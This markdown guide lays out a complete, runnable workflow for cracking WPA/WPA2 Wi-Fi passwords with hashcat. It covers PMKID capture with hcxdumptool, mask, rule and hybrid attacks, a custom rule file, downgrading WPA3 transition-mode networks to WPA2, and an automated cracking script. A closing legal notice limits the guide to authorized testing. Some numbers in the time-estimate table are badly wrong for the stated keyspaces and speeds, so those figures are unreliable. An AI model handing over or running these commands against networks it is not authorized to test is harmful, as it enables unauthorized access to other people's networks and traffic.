# Hashcat Optimization Guide & Rule Sets for WPA/WPA2/WPA3

## Table of Contents
1. [Hardware Setup](#hardware-setup)
2. [WPA2-PMKID Cracking](#wpa2-pmkid-cracking)
3. [Hashcat Masks](#hashcat-masks)
4. [Rule-Based Attacks](#rule-based-attacks)
5. [Performance Optimization](#performance-optimization)
6. [WPA3 Considerations](#wpa3-considerations)

---

## Hardware Setup

### GPU Requirements (2025-2026)

**Recommended GPUs for WPA cracking:**
- **NVIDIA RTX 4090**: ~1,500,000 H/s
- **NVIDIA RTX 4080**: ~1,200,000 H/s
- **AMD RX 7900 XTX**: ~900,000 H/s
- **NVIDIA RTX 3090**: ~850,000 H/s

**Budget options:**
- **NVIDIA RTX 3060**: ~350,000 H/s (good price/performance)
- **AMD RX 6600**: ~250,000 H/s

### Installing Hashcat

```bash
# Ubuntu/Debian/Kali
sudo apt update
sudo apt install hashcat hashcat-data

# Or latest from source
git clone https://github.com/hashcat/hashcat.git
cd hashcat
make
sudo make install

# Install NVIDIA CUDA drivers (for NVIDIA GPUs)
sudo apt install nvidia-cuda-toolkit

# Install OpenCL (for AMD GPUs)
sudo apt install ocl-icd-opencl-dev
```

### Verify Installation

```bash
# Check hashcat version
hashcat --version

# List GPUs
hashcat -I

# Benchmark WPA performance
hashcat -b -m 22000
```

---

## WPA2-PMKID Cracking

### Hash Mode 22000

Hashcat mode 22000 supports both:
- **PMKID** (clientless attack)
- **EAPOL** (traditional 4-way handshake)

### Convert Captures

```bash
# Convert pcapng to hashcat format using hcxpcapngtool
hcxpcapngtool -o hash.22000 capture.pcapng

# Show hash details
hashcat hash.22000 --show
```

### Basic Dictionary Attack

```bash
# Simple wordlist attack
hashcat -m 22000 hash.22000 wordlist.txt

# With rules
hashcat -m 22000 hash.22000 wordlist.txt -r rules/best64.rule

# Multiple wordlists
hashcat -m 22000 hash.22000 wordlist1.txt wordlist2.txt
```

---

## Hashcat Masks

### Mask Attack Syntax

| Placeholder | Character Set |
|------------|---------------|
| `?l` | Lowercase letters (a-z) |
| `?u` | Uppercase letters (A-Z) |
| `?d` | Digits (0-9) |
| `?s` | Special characters (!@#$%^&*...) |
| `?a` | All characters (l+u+d+s) |
| `?b` | Binary (0x00 - 0xFF) |

### Common WiFi Password Patterns

**8-character passwords (common minimum):**
```bash
# 8 lowercase
hashcat -m 22000 -a 3 hash.22000 ?l?l?l?l?l?l?l?l

# 8 digits (numeric patterns)
hashcat -m 22000 -a 3 hash.22000 ?d?d?d?d?d?d?d?d

# Lowercase + digits (e.g., password1)
hashcat -m 22000 -a 3 hash.22000 ?l?l?l?l?l?l?l?d
hashcat -m 22000 -a 3 hash.22000 ?l?l?l?l?l?l?d?d
```

**10-character passwords (ISP routers):**
```bash
# Many ISP routers use 10-char alphanumeric
hashcat -m 22000 -a 3 hash.22000 ?a?a?a?a?a?a?a?a?a?a

# Lowercase + numeric only (faster)
hashcat -m 22000 -a 3 hash.22000 ?1?1?1?1?1?1?1?1?1?1 -1 ?l?d
```

**Common ISP patterns:**
```bash
# UPPERCASE + digits (some routers)
hashcat -m 22000 -a 3 hash.22000 ?u?u?u?u?d?d?d?d

# Digits only (phone numbers as passwords)
hashcat -m 22000 -a 3 hash.22000 ?d?d?d?d?d?d?d?d?d?d

# Lowercase + 2 digits (common pattern)
hashcat -m 22000 -a 3 hash.22000 ?l?l?l?l?l?l?l?l?d?d
```

**Real-world mask examples:**
```bash
# "password" + year
hashcat -m 22000 -a 3 hash.22000 password20?d?d

# Phone number-like (10 digits)
hashcat -m 22000 -a 3 hash.22000 ?d?d?d?d?d?d?d?d?d?d

# Serial number format (ABC-123-XYZ)
hashcat -m 22000 -a 3 hash.22000 ?u?u?u-?d?d?d-?u?u?u
```

### Incremental Mask Attack

```bash
# Try all lengths from 8 to 10
hashcat -m 22000 -a 3 hash.22000 --increment --increment-min=8 --increment-max=10 ?a?a?a?a?a?a?a?a?a?a

# Only lowercase + digits, 8-12 characters
hashcat -m 22000 -a 3 hash.22000 --increment --increment-min=8 --increment-max=12 ?1?1?1?1?1?1?1?1?1?1?1?1 -1 ?l?d
```

### Custom Character Sets

```bash
# Create custom charset (no confusing characters)
hashcat -m 22000 -a 3 hash.22000 -1 abcdefghkmnpqrstuvwxyz23456789 ?1?1?1?1?1?1?1?1

# Hex only (MAC addresses as passwords)
hashcat -m 22000 -a 3 hash.22000 -1 0123456789abcdef ?1?1?1?1?1?1?1?1?1?1?1?1
```

---

## Rule-Based Attacks

### Built-in Rules

Hashcat comes with excellent default rules in `/usr/share/hashcat/rules/`:

**Best performing rules:**
```bash
# Best64 - excellent balance
hashcat -m 22000 hash.22000 wordlist.txt -r /usr/share/hashcat/rules/best64.rule

# Dive - more mutations
hashcat -m 22000 hash.22000 wordlist.txt -r /usr/share/hashcat/rules/dive.rule

# OneRuleToRuleThemAll - comprehensive
hashcat -m 22000 hash.22000 wordlist.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule

# Combinator attack
hashcat -m 22000 -a 1 hash.22000 wordlist1.txt wordlist2.txt
```

### Custom WiFi-Specific Rules

Create `wifi_optimized.rule`:

```
# Common password mutations for WiFi
# Append years (2020-2026)
$2$0$2$0
$2$0$2$1
$2$0$2$2
$2$0$2$3
$2$0$2$4
$2$0$2$5
$2$0$2$6

# Append common numbers
$1
$1$2
$1$2$3
$2$0$2$4
$!

# Capitalize first letter
c

# Capitalize first + append year
c $2$0$2$4
c $2$0$2$5

# Toggle case
T0
T1

# Append special characters
$!
$@
$#
$*

# Prepend numbers
^1
^2
^1^2
^1^2^3

# Duplicate word
d

# Reflect (reverse)
r

# Common substitutions (leetspeak)
sa@
se3
si1
so0
ss$
st+
```

Usage:
```bash
hashcat -m 22000 hash.22000 rockyou.txt -r wifi_optimized.rule
```

### Rule Functions Reference

| Function | Description | Example |
|----------|-------------|---------|
| `l` | Lowercase all | `Password` → `password` |
| `u` | Uppercase all | `password` → `PASSWORD` |
| `c` | Capitalize | `password` → `Password` |
| `C` | Lowercase first, uppercase rest | `password` → `pASSWORD` |
| `t` | Toggle case | `Password` → `pASSWORD` |
| `$X` | Append character X | `password` + `$1` → `password1` |
| `^X` | Prepend character X | `password` + `^1` → `1password` |
| `r` | Reverse | `password` → `drowssap` |
| `d` | Duplicate | `password` → `passwordpassword` |
| `sXY` | Replace X with Y | `password` + `sa@` → `p@ssword` |

---

## Performance Optimization

### Workload Tuning

```bash
# Maximum performance (may slow down system)
hashcat -m 22000 hash.22000 wordlist.txt -w 4

# Balanced (default)
hashcat -m 22000 hash.22000 wordlist.txt -w 2

# Low resource usage
hashcat -m 22000 hash.22000 wordlist.txt -w 1
```

### Kernel Optimization

```bash
# Optimized kernel (faster but uses more memory)
hashcat -m 22000 hash.22000 wordlist.txt -O

# Combine with max workload
hashcat -m 22000 hash.22000 wordlist.txt -O -w 4
```

### Multi-GPU

```bash
# Use all GPUs
hashcat -m 22000 hash.22000 wordlist.txt -w 4 -O

# Use specific GPUs (1 and 2)
hashcat -m 22000 hash.22000 wordlist.txt -d 1,2

# Show device info
hashcat -I
```

### Session Management

```bash
# Start session with name
hashcat -m 22000 hash.22000 wordlist.txt --session=wpa_crack

# Resume session
hashcat --session=wpa_crack --restore

# Check status
hashcat --session=wpa_crack --status

# Remove session
hashcat --session=wpa_crack --remove
```

### Performance Tweaks

```bash
# Show detailed status every 10 seconds
hashcat -m 22000 hash.22000 wordlist.txt --status --status-timer=10

# Set temperature limit (prevent overheating)
hashcat -m 22000 hash.22000 wordlist.txt --hwmon-temp-abort=90

# Disable potfile (don't save cracked hashes)
hashcat -m 22000 hash.22000 wordlist.txt --potfile-disable

# Loopback mode (use cracked passwords as candidates)
hashcat -m 22000 hash.22000 wordlist.txt --loopback
```

---

## WPA3 Considerations

### WPA3-SAE Hashes

**Important:** WPA3-SAE uses a different handshake (Dragonfly) than WPA2.

- Traditional hashcat **does NOT work** on pure WPA3-SAE handshakes
- WPA3 uses forward secrecy - captured handshakes cannot be cracked offline
- **Exception:** WPA2/WPA3 transition mode networks can still be attacked via WPA2

### Transition Mode Strategy

```bash
# If network supports both WPA2 and WPA3:
# 1. Capture WPA2 handshake (force client to use WPA2)
# 2. Use standard hashcat attack

# Check if transition mode
sudo iw dev wlan0 scan | grep -A 20 "WPA3"

# Force WPA2 connection if available
# Then capture and crack as normal WPA2
hashcat -m 22000 captured.22000 wordlist.txt
```

---

## Optimized Attack Workflow

### Complete WPA2-PMKID Attack

```bash
# 1. Capture PMKID
sudo hcxdumptool -i wlan0mon -o capture.pcapng --enable_status=1

# 2. Convert to hashcat format
hcxpcapngtool -o hashes.22000 capture.pcapng

# 3. Quick dictionary check
hashcat -m 22000 hashes.22000 rockyou.txt -O -w 4

# 4. Dictionary with rules
hashcat -m 22000 hashes.22000 rockyou.txt -r best64.rule -O -w 4

# 5. Mask attack (8-digit numeric)
hashcat -m 22000 -a 3 hashes.22000 ?d?d?d?d?d?d?d?d -O -w 4

# 6. Targeted mask (lowercase + 2 digits)
hashcat -m 22000 -a 3 hashes.22000 ?l?l?l?l?l?l?d?d -O -w 4

# 7. Show cracked passwords
hashcat -m 22000 hashes.22000 --show
```

### Time Estimates (RTX 4090)

| Attack Type | Keyspace | Estimated Time |
|------------|----------|----------------|
| 8 lowercase | 208 billion | ~2 hours |
| 8 lowercase+digits | 2.8 trillion | ~1 day |
| 8 alphanumeric | 218 trillion | ~6 weeks |
| 10 digits | 10 billion | ~8 minutes |
| RockYou + best64 | ~1 billion | ~10 minutes |

---

## Wordlists Recommendations

### Essential Wordlists

```bash
# RockYou (classic, 14M passwords)
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt

# SecLists (curated lists)
git clone https://github.com/danielmiessler/SecLists
# WiFi-specific: SecLists/Passwords/WiFi-WPA/

# CrackStation (1.5GB, very comprehensive)
# https://crackstation.net/crackstation-wordlist-password-cracking-dictionary.htm
```

### Generate Custom Wordlists

```bash
# CUPP - Common User Passwords Profiler
git clone https://github.com/Mebus/cupp
python3 cupp/cupp.py -i  # Interactive mode

# Create wordlist from website
cewl https://example.com -d 2 -m 8 -w custom_wordlist.txt

# Combine wordlists
cat wordlist1.txt wordlist2.txt > combined.txt
sort -u combined.txt > combined_unique.txt
```

---

## Advanced Techniques

### Prince Attack (Probability Infinite Chained Elements)

```bash
# Generate candidates by combining short wordlist
hashcat --stdout -a 6 short_wordlist.txt ?d?d | hashcat -m 22000 hash.22000

# Or use pp64 binary
./pp64.bin --pw-min=8 rockyou.txt | hashcat -m 22000 hash.22000
```

### Hybrid Attacks

```bash
# Wordlist + Mask (append)
hashcat -m 22000 -a 6 hash.22000 wordlist.txt ?d?d?d?d

# Mask + Wordlist (prepend)
hashcat -m 22000 -a 7 hash.22000 ?d?d?d?d wordlist.txt

# Example: "password" + 4 digits
hashcat -m 22000 -a 6 hash.22000 common_words.txt ?d?d?d?d
```

### Distributed Cracking (Multiple Machines)

```bash
# Machine 1 (skip 0, limit 50%)
hashcat -m 22000 hash.22000 wordlist.txt -s 0 -l $(($(wc -l < wordlist.txt) / 2))

# Machine 2 (skip 50%, no limit)
hashcat -m 22000 hash.22000 wordlist.txt -s $(($(wc -l < wordlist.txt) / 2))
```

---

## Scripts & Automation

### Auto-Crack Script

Create `auto_wpa_crack.sh`:

```bash
#!/bin/bash
# Automated WPA/WPA2 cracking workflow

HASH_FILE="$1"
OUTPUT_FILE="cracked.txt"

if [ -z "$HASH_FILE" ]; then
    echo "Usage: $0 <hash_file.22000>"
    exit 1
fi

echo "[*] Starting automated WPA cracking..."

# Phase 1: Common passwords
echo "[*] Phase 1: Top 1000 passwords"
hashcat -m 22000 "$HASH_FILE" top1000.txt -O -w 4

# Phase 2: RockYou
echo "[*] Phase 2: RockYou wordlist"
hashcat -m 22000 "$HASH_FILE" rockyou.txt -O -w 4

# Phase 3: RockYou + rules
echo "[*] Phase 3: RockYou with best64 rules"
hashcat -m 22000 "$HASH_FILE" rockyou.txt -r /usr/share/hashcat/rules/best64.rule -O -w 4

# Phase 4: Numeric patterns
echo "[*] Phase 4: 10-digit numeric"
hashcat -m 22000 -a 3 "$HASH_FILE" ?d?d?d?d?d?d?d?d?d?d -O -w 4

# Phase 5: Common masks
echo "[*] Phase 5: Common patterns (lowercase + 2 digits)"
hashcat -m 22000 -a 3 "$HASH_FILE" ?l?l?l?l?l?l?d?d -O -w 4

# Show results
echo "[+] Attack complete. Results:"
hashcat -m 22000 "$HASH_FILE" --show | tee "$OUTPUT_FILE"
```

---

## Troubleshooting

### Common Issues

**"No devices found"**
```bash
# Install OpenCL
sudo apt install ocl-icd-opencl-dev

# For NVIDIA
sudo apt install nvidia-opencl-dev

# Check detection
hashcat -I
```

**"Hashfile not found"**
```bash
# Verify hash format
head -n 5 hash.22000

# Should look like:
# WPA*01*PMKID*...
```

**"Temperature limit exceeded"**
```bash
# Increase limit (use with caution)
hashcat -m 22000 hash.22000 wordlist.txt --hwmon-temp-abort=95

# Or improve cooling
```

---

## Legal & Ethical Notice

**IMPORTANT:** This guide is for:
- ✅ Authorized penetration testing
- ✅ Your own networks
- ✅ Educational/research purposes with permission
- ✅ Security research on test networks

**NOT for:**
- ❌ Unauthorized network access
- ❌ Cracking others' WiFi passwords
- ❌ Any illegal activity

Unauthorized access is a crime in most jurisdictions.

---

## References

- **Hashcat Wiki:** https://hashcat.net/wiki/
- **Hashcat Forums:** https://hashcat.net/forum/
- **Example Hashes:** https://hashcat.net/wiki/doku.php?id=example_hashes
- **Rule-Based Attack:** https://hashcat.net/wiki/doku.php?id=rule_based_attack
- **Mask Attack:** https://hashcat.net/wiki/doku.php?id=mask_attack
- **PMKID Attack:** https://hashcat.net/forum/thread-7717.html
